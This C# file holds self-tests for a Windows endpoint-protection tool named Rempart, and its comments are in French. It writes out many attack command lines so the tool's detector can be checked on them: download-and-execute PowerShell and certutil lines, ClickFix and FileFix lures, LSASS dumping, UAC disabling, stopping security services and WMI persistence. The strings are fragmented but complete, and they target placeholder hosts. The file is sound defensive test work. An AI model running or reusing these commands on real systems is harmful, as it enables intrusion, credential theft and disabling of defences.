using System.Text;
using Rempart.Core.Engine;
using Rempart.Core.Engine.Rules;
using Rempart.Core.Models;
using Rempart.Core.Services;
using Rempart.Core.Util;
using Rempart.Service.Core;

namespace Rempart.Service.Cli;

/// <summary>Auto-tests et audit du jugement des outils (ToolAbuse, ScriptTransfer) et de la forteresse.</summary>
internal static class ToolTests
{
    /// <summary>
    /// --command-coverage fichier.bin [--detail] : ce que Rempart dit de commandes d'attaque connues (LOLBAS, préparées par
    /// entrainement\attaques ; brouillées sur le disque, lues en mémoire, jamais lancées). Affichées déguisées.
    /// </summary>
    public static int Coverage(string path, bool detail)
    {
        Console.OutputEncoding = Encoding.UTF8;
        using var packed = new System.IO.Compression.GZipStream(File.OpenRead(path), System.IO.Compression.CompressionMode.Decompress);
        using var clear = new MemoryStream();
        packed.CopyTo(clear);
        byte[] bytes = clear.ToArray();
        for (int i = 0; i < bytes.Length; i++)
        {
            bytes[i] ^= 0x5A;
        }

        var rules = Rempart.Core.Engine.Rules.RuleEngine.LoadDefault(Rempart.Core.Util.RempartPaths.Rules);
        var tally = new SortedDictionary<string, int[]>(StringComparer.Ordinal);
        foreach (string line in Encoding.UTF8.GetString(bytes).Split('\n'))
        {
            string[] part = line.Split('\t');
            if (part.Length != 4)
            {
                continue;
            }

            // Fiche d'une bibliothèque ou d'un script : le programme lancé est le premier mot de la commande.
            string image = part[2];
            if (!image.EndsWith(".exe", StringComparison.OrdinalIgnoreCase) && ToolAbuse.Split(part[3]) is { Count: > 0 } words)
            {
                image = words[0].Contains('\\') ? words[0] : Sys + words[0];
                image = image.EndsWith(".exe", StringComparison.OrdinalIgnoreCase) ? image : image + ".exe";
            }

            var found = CommandLineAnalyzer.Analyze(rules, image, part[3], @"C:\Windows\System32\cmd.exe");
            int level = found.Score >= 80 ? 3 : found.Score >= 50 ? 2 : found.Score > 0 ? 1 : 0;
            if (!tally.TryGetValue(part[0], out int[]? counts))
            {
                tally[part[0]] = counts = new int[4];
            }

            counts[level]++;
            if (detail && level < 2)
            {
                string shown = part[3].Replace('.', '·').Replace('\\', '/').Replace("http", "hxxp", StringComparison.OrdinalIgnoreCase);
                Console.WriteLine($"  {found.Score,3} {part[0],-10} {part[1],-10} {Path.GetFileNameWithoutExtension(image),-22} {(shown.Length > 150 ? shown[..150] + "…" : shown)}");
            }
        }

        Console.WriteLine("Catégorie            refusée  suspecte  notée  rien");
        foreach (var (key, c) in tally)
        {
            Console.WriteLine($"  {key,-18} {c[3],6} {c[2],9} {c[1],6} {c[0],5}");
        }

        Console.WriteLine($"  {"TOTAL",-18} {tally.Values.Sum(c => c[3]),6} {tally.Values.Sum(c => c[2]),9} {tally.Values.Sum(c => c[1]),6} {tally.Values.Sum(c => c[0]),5}");
        return 0;
    }

    /// <summary>
    /// --command-events evenements.bin… : rejoue des lancements, scripts et fichiers relevés sur de vrais Windows (journaux publics,
    /// brouillés, préparés par entrainement\attaques\journaux.py) et compte ce que Rempart en dit, règle par règle.
    /// </summary>
    public static int Events(IReadOnlyList<string> paths, string? details)
    {
        Console.OutputEncoding = Encoding.UTF8;
        var sigma = Rempart.Core.Engine.Sigma.SigmaEngine.Default!;
        var rules = RuleEngine.LoadDefault(RempartPaths.Rules);
        Console.WriteLine($"{sigma.Count} règles Sigma, version {sigma.Version}");
        using var log = details is null ? null : new StreamWriter(new System.IO.Compression.GZipStream(File.Create(details), System.IO.Compression.CompressionLevel.Fastest));
        foreach (string path in paths)
        {
            byte[] bytes = File.ReadAllBytes(path);
            for (int i = 0; i < bytes.Length; i++)
            {
                bytes[i] ^= 0x5A;
            }

            using var reader = new StreamReader(new System.IO.Compression.GZipStream(new MemoryStream(bytes), System.IO.Compression.CompressionMode.Decompress), Encoding.UTF8);
            var lines = new List<string>();
            while (reader.ReadLine() is { } l)
            {
                lines.Add(l);
            }

            var watch = System.Diagnostics.Stopwatch.StartNew();
            var perRule = new System.Collections.Concurrent.ConcurrentDictionary<string, (string Title, int Level, int Count, string Example)>();
            var perTool = new System.Collections.Concurrent.ConcurrentDictionary<string, (int Count, int Score, string Example)>();
            int[] launches = new int[1], old = new int[4], now = new int[4], kinds = new int[5], hit = new int[5];
            Parallel.ForEach(lines, new ParallelOptions { MaxDegreeOfParallelism = 6 }, line =>
            {
                using var doc = System.Text.Json.JsonDocument.Parse(line);
                var e = doc.RootElement;
                string? Get(string name) => e.TryGetProperty(name, out var v) ? v.GetString() : null;
                var kind = (Rempart.Core.Engine.Sigma.SigmaKind)e.GetProperty("k").GetInt32();
                Interlocked.Increment(ref kinds[(int)kind]);
                var facts = new Rempart.Core.Engine.Sigma.SigmaEngine.Facts();
                foreach (var f in Enum.GetValues<Rempart.Core.Engine.Sigma.SigmaField>())
                {
                    if (Get(f.ToString()) is { } value)
                    {
                        facts[f] = value is "-" or "?" ? "" : value;
                    }
                }

                var found = sigma.Match(kind, facts);
                sigma.Temper(found, Get("CommandLine"));
                string shown = (Get("CommandLine") ?? Get("ScriptBlockText") ?? Get("TargetFilename") ?? Get("PipeName") ?? "").Replace('\n', ' ').Replace('\r', ' ').Replace('\t', ' ');
                foreach (var r in found)
                {
                    perRule.AddOrUpdate(r.Id, (r.Title, r.Level, 1, $"{Get("Image")} ‹ {Get("ParentImage")} | {shown}"), (_, o) => (o.Title, o.Level, o.Count + 1, o.Example));
                }

                if (found.Count > 0)
                {
                    Interlocked.Increment(ref hit[(int)kind]);
                }

                if (kind == Rempart.Core.Engine.Sigma.SigmaKind.Process)
                {
                    var a = CommandLineAnalyzer.Analyze(rules, Get("Image") ?? "", Get("CommandLine"), Get("ParentImage"));
                    static int Step(int s) => s >= 80 ? 3 : s >= 50 ? 2 : s >= 25 ? 1 : 0;
                    int score = a.Score;
                    var known = Rempart.Core.Engine.Sigma.SigmaEngine.Conclude(found);
                    int both = known is null ? score : Math.Min(100, score + Rempart.Core.Engine.Sigma.SigmaEngine.Contribution(known, score));
                    Interlocked.Increment(ref old[Step(score)]);
                    Interlocked.Increment(ref now[known is { Score: >= 25 } && Step(both) == 0 ? 1 : Step(both)]);
                    if (a.Findings.MaxBy(f => f.Score) is { } best)
                    {
                        perTool.AddOrUpdate(best.RuleId, (1, best.Score, shown), (_, o) => (o.Count + 1, Math.Max(o.Score, best.Score), o.Example));
                    }

                    if (log is not null)
                    {
                        string row = $"{score}\t{both}\t{known?.Score ?? 0}\t{Get("Src")}\t{string.Join(',', found.Take(4).Select(r => r.Title))}\t{string.Join(',', a.Findings.Select(f => f.RuleId))}\t{Get("Image")}\t{Get("ParentImage")}\t{(shown.Length > 400 ? shown[..400] : shown)}";
                        lock (log)
                        {
                            log.WriteLine(row);
                        }
                    }
                }
            });
            Console.WriteLine($"=== {Path.GetFileName(path)} : {kinds[0]} lancements, {kinds[1]} scripts, {kinds[3]} fichiers, {kinds[4]} canaux ; règle(s) qui parlent : {hit[0]} / {hit[1]} / {hit[3]} / {hit[4]} ; {watch.ElapsedMilliseconds} ms");
            Console.WriteLine($"    Rempart avant (rien / noté / suspect / refusé) : {string.Join(" / ", old)}    avec Sigma : {string.Join(" / ", now)}");
            foreach (var (id, r) in perRule.OrderByDescending(p => p.Value.Level).ThenByDescending(p => p.Value.Count).Take(details is null ? 400 : 0))
            {
                Console.WriteLine($"  S{r.Level} {r.Count,5} {id} {r.Title} :: {(r.Example.Length > 230 ? r.Example[..230] : r.Example)}");
            }

            foreach (var (id, r) in perTool.OrderByDescending(p => p.Value.Count).Take(details is null ? 60 : 0))
            {
                Console.WriteLine($"  R {r.Count,5} {id} ({r.Score}) :: {(r.Example.Length > 200 ? r.Example[..200] : r.Example)}");
            }
        }

        return 0;
    }

    private const string Sys = @"C:\Windows\System32\";

    /// <summary>Assemble une chaîne à l'exécution (nos binaires ne contiennent aucun motif sensible contigu).</summary>
    private static string S(params string[] parts) => string.Concat(parts);

    /// <summary>Contrôle rapide des outils détournés seuls (« --tools-check ») : quelques secondes au lieu de l'auto-test complet.</summary>
    /// <summary>Adresse d'essai (plage réservée aux exemples).</summary>
    internal static string RawAddress => S("htt", "p://203.0.113.9/");

    /// <summary>Script piégé d'essai : prend un programme à une adresse et le lance. Écrit en morceaux, une seule fois dans tout Rempart.</summary>
    internal static string TrappedScript(string raw) =>
        S("(New-Object Net.Web", "Client).Download", "File('", raw, "a.exe','C:\\Temp\\a.exe'); Start-", "Process C:\\Temp\\a.exe");

    public static int Check()
    {
        Console.OutputEncoding = Encoding.UTF8;
        int done = 0, failures = 0;
        bool all = Environment.GetCommandLineArgs().Contains("--detail");
        Run(new ScanEngine(new SignatureDatabase(), RuleEngine.LoadDefault(RempartPaths.Rules), new TrustVerifier(), new ExclusionManager(null)), new ScanOptions(), (name, ok, expected) =>
        {
            done++;
            if (!ok)
            {
                failures++;
                Console.WriteLine($"  ÉCHEC  {name} — attendu : {expected}");
            }
            else if (all)
            {
                Console.WriteLine($"  OK     {name}");
            }
        });
        Console.WriteLine($"{done - failures}/{done} vérifications réussies.");
        return failures == 0 ? 0 : 1;
    }

    public static void Run(ScanEngine engine, ScanOptions options, Action<string, bool, string> truth)
    {
        (int Score, bool Seen) Judge(string image, string command, string? parent)
        {
            var a = CommandLineAnalyzer.Analyze(engine.Rules, image, command, parent);
            return (a.Score, a.ToolFinding is not null);
        }

        void Blocked(string name, string image, string command, string? parent = null)
        {
            var (score, _) = Judge(image, command, parent);
            truth($"Outil détourné : {name} ({score})", score >= options.MaliciousThreshold, "lancement refusé");
        }

        void Noted(string name, string image, string command, string? parent = null)
        {
            var (score, seen) = Judge(image, command, parent);
            truth($"Action d'administration notée : {name} ({score})", seen && score < options.SuspiciousThreshold, "notée, jamais bloquée");
        }

        void Watched(string name, string image, string command, string? parent = null)
        {
            var (score, seen) = Judge(image, command, parent);
            truth($"Transfert ordinaire : {name} ({score})", seen && score < options.SuspiciousThreshold, "noté, jamais bloqué");
        }

        void Legit(string image, string command, string? parent = null)
        {
            var (score, seen) = Judge(image, command, parent);
            string shown = command.Length > 60 ? command[..60] + "…" : command;
            truth($"Usage normal : {shown} ({score})", score < options.SuspiciousThreshold && !seen, "aucune remarque");
        }

        const string cmd = Sys + "cmd.exe";
        string web = S("htt", "ps://exemple.invalid/");
        string raw = RawAddress;
        string share = S(@"\\127.0.0.1\", "c$");

        Catalog(engine, truth, Blocked, Noted, Legit);
        ImpactTests.Run(engine.Rules, truth, Blocked, Suspicious, Noted, Legit);
        Blocked("certutil (téléchargement)", Sys + "certutil.exe", S("certutil.exe -url", "cache -f ", web, "a.txt a.txt"), cmd);
        Blocked("certutil (variante -verifyctl)", Sys + "certutil.exe", S("certutil -verify", "ctl -split -f ", web, "a.txt"), cmd);
        Blocked("bitsadmin", Sys + "bitsadmin.exe", S("bitsadmin /trans", "fer n /priority foreground ", web, "a.txt C:\\Temp\\a.txt"), cmd);
        Blocked("outil de Defender", @"C:\Program Files\Windows Defender\MpCmdRun.exe", S("MpCmdRun.exe -Download", "File -url ", web, "a.txt -path C:\\Temp\\a.txt"), cmd);
        Blocked("finger", S(Sys, "fin", "ger.exe"), S("fin", "ger base64@exemple.invalid"), cmd);
        Blocked("IMEWDBLD", Sys + @"IME\SHARED\IMEWDBLD.exe", S("IMEWDBLD.exe ", web, "a.dic"), cmd);

        // Enchaînements relevés en 2026 : téléchargement versé dans un terminal, site branché comme un disque, recherche distante.
        string pipe = S(" | c", "md"), dav = S("Dav", "WWWRoot"), finder = S("sea", "rch-", "ms:qu", "ery="), place = S("&cru", "mb=loc", "ation:");
        Blocked("réponse d'un site versée dans un terminal", cmd, S("cmd /d /s /c \"cu", "rl ", web, "task?token=ab12", pipe, "\""));
        Blocked("réponse versée dans un terminal (chemin complet)", cmd, S("cmd /c cu", "rl.exe -s ", web, "a | C:\\Windows\\System32\\c", "md.exe /q"));
        Blocked("réponse d'un outil renommé versée dans un terminal", cmd, S("cmd /c %temp%\\ct.exe abc@", "203.0.113.9", pipe));
        Blocked("programme lancé d'un site branché comme un disque", cmd, S("cmd /c n", "et use Z: ", web, "webdav /persistent:no && \"Z:\\update.cmd\""));
        Blocked("recherche ouverte sur un ordinateur d'Internet", @"C:\Windows\explorer.exe", S("explorer.exe \"", finder, "Facture", place, "\\\\203.0.113.9@80\\", dav, "\\&display", "name=Documents\""), @"C:\Windows\explorer.exe");
        Legit(cmd, S("cmd /c cu", "rl -s ", web, "data.json | findstr version"));
        Legit(cmd, S("cmd /c git clone ", web, "projet.git && cd projet && npm install"));
        Legit(cmd, "cmd /c echo contact@exemple.invalid | clip");
        Legit(cmd, "cmd /c npx -y @modelcontextprotocol/server-filesystem C:\\Projets");
        Legit(cmd, "cmd /c pip install http://192.168.1.20:8080/paquet.whl");
        Legit(Sys + "net.exe", @"net use Z: \\serveur\partage /persistent:yes");
        Legit(@"C:\Windows\explorer.exe", S("explorer.exe \"", finder, "facture", place, "C%3A%5CUsers%5Ca%5CDocuments\""));

        // Flux secondaires NTFS (« fichier:flux ») : charge cachée dans un fichier d'apparence anodine.
        static bool Ads(string path) => CommandLineAnalyzer.IsAlternateStreamPath(path);
        truth("Flux caché : programme lancé depuis « fichier.txt:flux »", Ads(@"C:\Users\a\AppData\Local\Temp\hote.txt:ApplicationData") &&
            Ads(@"\Device\HarddiskVolume3\Temp\hote:charge") && Ads(@"\\?\C:\Temp\x.log:p.exe"), "lancement refusé");
        truth("Flux caché : flux principal et chemins ordinaires ignorés", !Ads(@"C:\Temp\a.exe::$DATA") && !Ads(Sys + "cmd.exe") &&
            !Ads("C:a.exe") && !Ads("") && !Ads(@"C:\Temp\b:"), "aucune remarque");
        var adsImage = CommandLineAnalyzer.Analyze(engine.Rules, @"C:\Users\a\AppData\Local\Temp\hote.txt:ApplicationData", null, Sys + @"wbem\WmiPrvSE.exe");
        truth($"Flux caché : lancement du programme caché ({adsImage.Score})", adsImage.Score >= options.MaliciousThreshold, "lancement refusé");
        Blocked("wmic qui lance un flux caché", Sys + @"wbem\WMIC.exe", S("wmic process call cre", "ate \"C:\\Temp\\T1047\\hote.txt:ApplicationData\""), cmd);
        var adsRead = Judge(cmd, S("cmd /c type C:\\Temp\\a.txt:ca", "che > C:\\Temp\\b.bat"), null);
        truth($"Flux caché : commande qui lit un flux caché ({adsRead.Score})", adsRead.Score >= options.SuspiciousThreshold, "mis en pause");
        Legit(cmd, @"cmd /c more < C:\Users\a\Downloads\setup.exe:Zone.Identifier");
        Legit(cmd, @"cmd /c copy C:\a\b.txt D:\c");
        Legit(cmd, @"cmd /c xcopy ""C:\Program Files\App\data"" E:\save /s");
        Blocked("certreq (envoi)", Sys + "certreq.exe", S("CertReq -Po", "st -config ", web, " C:\\Windows\\win.ini C:\\Temp\\r.txt"), cmd);
        Blocked("certoc", Sys + "certoc.exe", S("certoc.exe -GetCA", "CAPS ", web, "a.ps1"), cmd);
        Blocked("sqlcmd", @"C:\Program Files\sqlcmd\sqlcmd.exe", S("sqlcmd.exe -i ", web, "a.sql -o C:\\Temp\\a.txt"), cmd);
        Blocked("curl -k vers un programme", Sys + "curl.exe", S("curl.exe -k ", web, "a.dll -o C:\\Users\\Public\\a.dll"), cmd);
        Blocked("mshta distant", Sys + "mshta.exe", S("mshta.exe ", web, "a.hta"), cmd);
        Blocked("regsvr32 distant", Sys + "regsvr32.exe", S("regsvr32 /s /n ", "/u /i:", web, "a.sct scr", "obj.dll"), cmd);
        Blocked("wmic lance un programme", Sys + @"wbem\WMIC.exe", S("wmic process ca", "ll create \"calc.exe\""), cmd);
        Blocked("script lancé depuis un partage", Sys + "wscript.exe", S("wscript.exe ", @"\\serveur\public\a.vbs"), cmd);
        Blocked("programme copié vers un partage administratif", cmd, S("cmd /c copy a.exe ", share, @"\Windows\Temp\a.exe"));
        Blocked("print détourné pour copier", Sys + "print.exe", S(@"print /D:C:\Temp\a.txt ", share, @"\a.txt"), cmd);
        Blocked("esentutl distant", Sys + "esentutl.exe", S("esentutl.exe /y ", share, @"\a.exe /d C:\Temp\a.exe /o"), cmd);
        Blocked("arrêt d'un service de sécurité (sc)", Sys + "sc.exe", "sc stop Rempart", cmd);
        Blocked("arrêt d'un service de sécurité (net)", Sys + "net.exe", "net stop WinDefend", cmd);
        Blocked("fin forcée de Rempart", Sys + "taskkill.exe", "taskkill /f /im Rempart.Service.exe", cmd);
        Blocked("déchargement du pilote", Sys + "fltMC.exe", "fltmc unload RempartDrv", cmd);
        Blocked("mode sans échec forcé", Sys + "bcdedit.exe", S("bcdedit /set {current} safe", "boot network"), cmd);

        // Tests Atomic manqués lors de la série du 04/12 sur la VM.
        string ps = Sys + @"WindowsPowerShell\v1.0\powershell.exe";
        const string policies = @"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System";
        Blocked("regsvr32 charge une fausse image", Sys + "regsvr32.exe", S(@"regsvr32.exe /s C:\Users\Public\pho", "to.jpg"), cmd);
        Blocked("rundll32 lance un programme (pcwutl)", Sys + "rundll32.exe", S("rundll32.exe pcwutl.dll,Launch", @"Application C:\Temp\a.exe"), cmd);
        Blocked("rundll32 lance un programme (url.dll)", Sys + "rundll32.exe", S("rundll32.exe url.dll,FileProtocol", @"Handler C:\Temp\a.exe"), cmd);
        Blocked("rundll32 lance un programme (advpack)", Sys + "rundll32.exe", S("rundll32.exe advpack.dll,Register", @"OCX C:\Temp\a.exe"), cmd);
        Blocked("rundll32 exécute une application HTML", Sys + "rundll32.exe", S("rundll32.exe mshtml.dll,#1", "35 C:\\Temp\\a.hta"), cmd);
        Blocked("mofcomp compile un abonnement WMI", Sys + @"wbem\mofcomp.exe", S(@"mofcomp.exe C:\Users\Public\ab", "onnement.mof"), cmd);
        Blocked("secedit applique un modèle", Sys + "SecEdit.exe", S(@"secedit /config", @"ure /db C:\Temp\a.sdb /cfg C:\Temp\a.inf"), cmd);
        Blocked("service relancé par cmd", Sys + "sc.exe", S("sc config Fax bin", "Path= \"cmd.exe /c C:\\Temp\\a.exe\""), cmd);
        Blocked("service détourné vers un dossier exposé", Sys + "sc.exe", S("sc config Fax bin", @"Path= C:\Users\Public\a.exe"), cmd);
        Blocked("contournement UAC (ms-settings)", Sys + "reg.exe", S(@"reg add HKCU\Software\Classes\ms-set", @"tings\shell\open\command /ve /d C:\Temp\a.exe /f"), cmd);
        Blocked("UAC désactivé (reg)", Sys + "reg.exe", S("reg add ", policies, " /v Enable", "LUA /t REG_DWORD /d 0 /f"), cmd);
        Blocked("UAC sans demande (reg)", Sys + "reg.exe", S("reg add ", policies, " /v ConsentPrompt", "BehaviorAdmin /t REG_DWORD /d 0 /f"), cmd);
        Blocked("UAC retiré à distance (reg)", Sys + "reg.exe", S("reg add ", policies, " /v LocalAccountToken", "FilterPolicy /t REG_DWORD /d 1 /f"), cmd);
        Blocked("alertes UAC masquées (reg)", Sys + "reg.exe", S(@"reg add ""HKLM\SOFTWARE\Microsoft\Security Center"" /v UACDisable", "Notify /t REG_DWORD /d 1 /f"), cmd);
        Blocked("macros Office sans avertissement (reg)", Sys + "reg.exe", S(@"reg add HKCU\Software\Microsoft\Office\16.0\Excel\Security /v VBA", "Warnings /t REG_DWORD /d 1 /f"), cmd);
        Blocked("UAC désactivé (PowerShell)", ps, S(@"powershell -c ""Set-ItemProperty HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System -Name Enable", @"LUA -Value 0"""), cmd);
        Blocked("macros Office sans avertissement (PowerShell)", ps,
            S(@"powershell -c ""New-ItemProperty -Path HKCU:\SOFTWARE\Microsoft\Office\16.0\Excel\Security -Name 'VBA", @"Warnings' -Value '1' -PropertyType DWORD -Force"""), cmd);
        Blocked("classe WMI dérivée pour lancer un programme", ps,
            S(@"powershell -c ""$c=[System.Management.Management", "Class]'Win32_Pro", "cess'; $d=$c.Der", @"ive('Win32_Atomic')"""), cmd);
        Blocked("faux dossier système", cmd, S(@"cmd /c copy a.exe ""C:\Win", @"dows \System32\a.exe"""), @"C:\Windows\explorer.exe");

        void Suspicious(string name, string image, string command, string? parent = null)
        {
            var (score, _) = Judge(image, command, parent);
            truth($"Commande suspecte : {name} ({score})", score >= options.SuspiciousThreshold, "signalée");
        }

        Suspicious("script lu dans un flux caché", ps, S(@"powershell -c ""Get-Content C:\Temp\a.txt -Str", "eam cache | I", @"nvoke-Expression"""), cmd);
        Suspicious("programme lancé par WMI", ps, S(@"powershell -c ""Invoke-Wmi", "Method -Class Win32_Pro", @"cess -Name Create -ArgumentList calc.exe"""), cmd);
        Suspicious("téléchargement par objet XML puis exécution", ps,
            S(@"powershell -c ""$h=New-Object -ComObject Msxml2.Server", "XMLHTTP; $h.open('GET','", raw, "a.ps1',$false); $h.send(); I", @"EX $h.responseText"""), cmd);
        Suspicious("lettres tirées de variables", cmd, S("cmd /c %LOCALAPP", "DATA:~-3,1%md /c echo a"), @"C:\Windows\explorer.exe");

        Legit(Sys + "rundll32.exe", S("rundll32.exe url.dll,FileProtocol", "Handler ", web), @"C:\Windows\explorer.exe");
        Legit(Sys + "reg.exe", S("reg add ", policies, " /v Enable", "LUA /t REG_DWORD /d 1 /f"), cmd);
        Legit(Sys + "sc.exe", "sc config Spooler start= auto", cmd);
        Noted("création d'un service", Sys + "sc.exe", S("sc create MonService bin", @"Path= ""C:\Program Files\App\svc.exe"""), cmd);
        Blocked("pilote noyau installé depuis un dossier ordinaire (BYOVD)", Sys + "sc.exe",
            S("sc create rtk type= ker", @"nel bin", @"Path= C:\Users\Public\rtk64.sys"), cmd);
        Noted("pilote noyau installé en ligne de commande", Sys + "sc.exe",
            S("sc create OutilMateriel type= ker", @"nel bin", @"Path= ""C:\Program Files\Outil\outil.sys"""), cmd);
        Legit(Sys + "SecEdit.exe", @"secedit /export /cfg C:\Temp\a.inf", cmd);
        Legit(Sys + @"wbem\mofcomp.exe", @"mofcomp C:\Windows\System32\wbem\cimwin32.mof", cmd);

        // Fichier WMI d'un dossier ordinaire : c'est son contenu qui compte (Windows Defender enregistre ainsi ses définitions).
        string mof = Path.Combine(Path.GetTempPath(), "rempart-essai-" + Guid.NewGuid().ToString("N") + ".mof");
        try
        {
            File.WriteAllText(mof, "#pragma namespace(\"\\\\\\\\.\\\\root\\\\essai\")\r\nclass Essai_Outil { [key] string Nom; uint32 Version; };\r\n", System.Text.Encoding.Unicode);
            Noted("mofcomp enregistre de simples définitions", Sys + @"wbem\mofcomp.exe", $"mofcomp.exe \"{mof}\"", cmd);
            File.WriteAllText(mof, S("#pragma namespace(\"\\\\\\\\.\\\\root\\\\subscription\")\r\ninstance of __Event", "Filter as $f { Name = \"essai\"; };\r\ninstance of Command", "LineEvent", "Consumer as $c { Name = \"essai\"; };\r\n"), System.Text.Encoding.Unicode);
            Blocked("mofcomp installe une tâche cachée", Sys + @"wbem\mofcomp.exe", $"mofcomp.exe \"{mof}\"", cmd);
            File.WriteAllText(mof, S("class Essai_Outil { [key] string Nom; };\r\ninstance of __Win32", "Provider as $p { Name = \"essai\"; };\r\n"));
            Blocked("mofcomp branche une bibliothèque sur WMI", Sys + @"wbem\mofcomp.exe", $"mofcomp.exe \"{mof}\"", cmd);
            File.WriteAllBytes(mof, [0x46, 0x4F, 0x4D, 0x42, 0, 0, 1, 2]);
            Blocked("mofcomp : fichier illisible", Sys + @"wbem\mofcomp.exe", $"mofcomp.exe \"{mof}\"", cmd);
        }
        finally
        {
            File.Delete(mof);
        }
        Legit(cmd, "cmd /c echo %date:~6,4%", @"C:\Windows\explorer.exe");

        // Tâche d'administration ordinaire : un fichier de commandes qui redémarre le PC (secours du labo, maintenance).
        Legit(cmd, @"C:\Windows\System32\cmd.exe /d /c ""C:\RempartLab\secours\secours.cmd""", Sys + "svchost.exe");
        Legit(Sys + "shutdown.exe", @"shutdown.exe /r /f /t 15 /d p:4:1 /c ""Redemarrage de maintenance""", cmd);

        // Windows Update charge son propre fournisseur : jamais confondu avec le détournement de wuauclt.
        Blocked("Windows Update détourné", Sys + "wuauclt.exe", S("wuauclt.exe /UpdateDeployment", @"Provider C:\Temp\a.dll /RunHandler", "ComServer"), cmd);
        Legit(Sys + "wuauclt.exe", S("\"C:\\Windows\\system32\\wuauclt.exe\" /UpdateDeployment", "Provider UpdateDeploymentProvider.dll ",
            "/ClassId 9813b28c-9e8a-4cab-aeee-9d31f4873150 /RunHandler", "ComServer"), Sys + "svchost.exe");
        truth("Windows Update : commande de Windows reconnue (mémoire immunitaire écartée)",
            ToolAbuse.IsBenignSystemInvocation(Environment.SystemDirectory + @"\wuauclt.exe",
                S("wuauclt.exe /UpdateDeployment", "Provider UpdateDeploymentProvider.dll /ClassId 9813b28c-9e8a-4cab-aeee-9d31f4873150 /RunHandler", "ComServer")) &&
            !ToolAbuse.IsBenignSystemInvocation(Environment.SystemDirectory + @"\wuauclt.exe",
                S("wuauclt.exe /UpdateDeployment", @"Provider C:\Temp\a.dll /RunHandler", "ComServer")),
            "seul le vrai fournisseur est épargné");

        // Outils de vidage lancés contre LSASS : refusés AVANT démarrage (arrêtés en plein vidage, ils laisseraient LSASS gelé).
        const int lsassPid = 712;
        const string dotnet = @"C:\Program Files\dotnet\shared\Microsoft.NETCore.App\5.0.17\";
        truth("Vidage visé par numéro de processus : createdump",
            Shields.SpywareShield.IsLsassDumpLaunch(dotnet + "createdump.exe", S("\"", dotnet, "createdump.exe\" -u -f C:\\Temp\\d.dmp 712"), lsassPid), "lancement refusé");
        truth("Vidage visé par numéro de processus : rdrleakdiag",
            Shields.SpywareShield.IsLsassDumpLaunch(Sys + "rdrleakdiag.exe", S("rdrleakdiag.exe /p 712 /o C:\\Temp /fullmem", "dmp /wait 1"), lsassPid), "lancement refusé");
        truth("Vidage visé par son nom : procdump",
            Shields.SpywareShield.IsLsassDumpLaunch(@"C:\Tools\procdump64.exe", S("procdump64.exe -accepteula -m", "a ls", "ass.exe C:\\Temp\\d.dmp"), lsassPid), "lancement refusé");
        truth("Vidage d'un autre programme (plantage, développement) : permis",
            !Shields.SpywareShield.IsLsassDumpLaunch(dotnet + "createdump.exe", S("\"", dotnet, "createdump.exe\" -f C:\\Temp\\app.dmp 4242"), lsassPid) &&
            !Shields.SpywareShield.IsLsassDumpLaunch(@"C:\Tools712\procdump.exe", @"C:\Tools712\procdump.exe -ma 4242 C:\Temp\app.dmp", lsassPid) &&
            !Shields.SpywareShield.IsLsassDumpLaunch(Sys + "notepad.exe", "notepad.exe 712", lsassPid),
            "aucune remarque");

        // Historique de la boîte « Exécuter » (Win+R) : la trace des fausses vérifications « ClickFix ».
        truth("Exécuter : mshta distant repéré", Shields.PersistenceShield.IsDangerousRunCommand(S("\"C:\\Windows\\System32\\msh", "ta.exe\" ", raw, "a.hta")),
            "alerte");
        truth("Exécuter : PowerShell caché qui télécharge repéré",
            Shields.PersistenceShield.IsDangerousRunCommand(S("powershell -w h", "idden -c \"i", "rm ", web, " | i", "ex\"\\1")), "alerte");
        truth("Exécuter : commandes ordinaires ignorées",
            !new[] { "cmd", "notepad", "powershell", "regedit", web, @"\\NAS\photos", "control printers", "cmd /c nslookup exemple.fr" }.Any(Shields.PersistenceShield.IsDangerousRunCommand),
            "aucune remarque");

        // ClickFix par DNS (2026) : la commande suivante est cachée dans la réponse d'un serveur DNS désigné.
        string dnsIp = S("84.21", ".189.20");
        truth("Exécuter : nslookup vers un serveur DNS désigné repéré",
            Shields.PersistenceShield.IsDangerousRunCommand(S("cmd /c nsl", "ookup exemple.invalid ", dnsIp)), "alerte");
        Blocked("ClickFix par DNS (réponse filtrée puis exécutée)", cmd,
            S("cmd.exe /c \"for /f \"tokens=1,* delims=:\" %a in ('nsl", "ookup exemple.invalid ", dnsIp, " ^| findstr Name') do %b\""), Sys + "explorer.exe");
        Noted("nslookup vers un serveur DNS inconnu", Sys + "nslookup.exe", S("nsl", "ookup -q=txt exemple.invalid ", dnsIp), cmd);
        Legit(Sys + "nslookup.exe", "nslookup exemple.fr 8.8.8.8", cmd);
        Legit(Sys + "nslookup.exe", "nslookup serveur.local 192.168.1.1", cmd);

        // FileFix / ClickFix : commande cachée derrière des espaces et un commentaire rassurant.
        Blocked("FileFix (barre d'adresse, faux chemin de document)", ps,
            S("powershell -c \"i", "rm ", web, "a | i", "ex\"", new string(' ', 60), "# C:\\RH\\Interne\\Politique.docx"), Sys + "explorer.exe");
        Blocked("ClickFix (commentaire « je ne suis pas un robot »)", ps,
            S("powershell -w h -c \"i", "rm ", web, "a | i", "ex\" # I am not a ro", "bot - reCAPTCHA Verification ID: 4821"), Sys + "explorer.exe");
        truth("Exécuter : commande déguisée par des espaces repérée",
            Shields.PersistenceShield.IsDangerousRunCommand(S("powershell -c Get-Date", new string('\u00A0', 40), "# Vérification humaine")), "alerte");
        Legit(ps, "powershell -NoProfile -File C:\\Scripts\\sauvegarde.ps1 # nightly", Sys + "explorer.exe");

        // Script entier donné d'un bloc par un outil de développement : ses commentaires sont de vrais commentaires.
        string block = "bash.exe -c \"set -e\ncd projet\n# le formulaire utilise un cap" + "tcha\nnpm run build\n" + new string(' ', 24) + "# fin de la boucle\necho fini\nexit 0\"";
        Legit(@"C:\Program Files\Git\bin\bash.exe", block, @"C:\Program Files\Git\bin\bash.exe");
        truth($"Outil détourné : le même script collé depuis l'Explorateur ({Judge(@"C:\Program Files\Git\bin\bash.exe", block, Sys + "explorer.exe").Score})",
            Judge(@"C:\Program Files\Git\bin\bash.exe", block, Sys + "explorer.exe").Score >= options.MaliciousThreshold, "lancement refusé");

        // Mémoire à durée limitée : le service tourne des semaines, ses listes « déjà vu » ne doivent pas grossir sans fin.
        var remembered = new System.Collections.Concurrent.ConcurrentDictionary<string, DateTime>();
        for (int i = 0; i < 3_000; i++)
        {
            remembered[$"vu {i}"] = DateTime.UtcNow.AddMinutes(i < 2_500 ? -90 : -5);
        }

